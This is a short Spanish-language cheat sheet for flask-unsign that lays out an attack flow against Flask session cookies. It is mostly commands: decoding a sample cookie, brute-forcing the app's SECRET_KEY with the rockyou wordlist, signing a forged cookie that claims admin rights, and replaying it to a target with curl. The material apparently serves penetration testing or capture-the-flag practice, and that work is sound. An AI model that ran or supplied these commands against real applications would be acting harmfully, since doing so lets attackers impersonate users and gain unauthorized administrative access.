# flask-unsign — cheatsheet
> Cookies de sesión Flask (no JWT)

## Instalación
```bash
pip install flask-unsign --break-system-packages
```

## Flujo de ataque

### 1. Decodificar cookie (ver contenido)
```bash
flask-unsign --decode --cookie '.eJwlzj0KwzAMQOG7eO4QSZZi5zJB1g_t6jRT6d1r6Prgg_cpZ864nuV4zzse5Xx5OQqKEJLWDEgYxruC0MBeHTfPJtQVQ6FTeIb7nhulVWvAXEUHNrLOZuKdxIh5wdp4w5EYQV2wVqbQZShZhzbATgmuucJorayR-4r5v4Hy_QHNTS-h.atKe-A.UhI3JKn3X-ZarB05Gid1PDhkld4'
```

### 2. Crackear SECRET_KEY
### Ver solo que datos hay
```bash
flask-unsign --unsign --cookie 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjMiLCJuYW1lIjoiMTIzIiwicm9sZSI6InVzZXIiLCJpYXQiOjE3ODc0MTg0MzIwODJ9.doZgQvD9FXqoyZVnPd8FG_RvSKBXvZyBhF3uLpqwqEo'
```
### Ver que hay y crakiar el secret
```bash
flask-unsign --unsign --cookie '.eJwlzj0KwzAMQOG7eO4QSZZi5zJB1g_t6jRT6d1r6Prgg_cpZ864nuV4zzse5Xx5OQqKEJLWDEgYxruC0MBeHTfPJtQVQ6FTeIb7nhulVWvAXEUHNrLOZuKdxIh5wdp4w5EYQV2wVqbQZShZhzbATgmuucJorayR-4r5v4Hy_QHNTS-h.atKe-A.UhI3JKn3X-ZarB05Gid1PDhkld4' \
  --wordlist /usr/share/wordlists/rockyou.txt \
  --no-literal-eval
```

### Forjar cookie como admin
```bash
flask-unsign --sign \
  --cookie "{'username': 'admin', 'rol': 'true'}" \
  --secret 'SECRET_ENCONTRADA'
```

### Usar la cookie forjada
```bash
# Con curl
curl -H "Cookie: session=COOKIE_FORJADA" http://target/

# O en DevTools → Application → Cookies → editar valor
```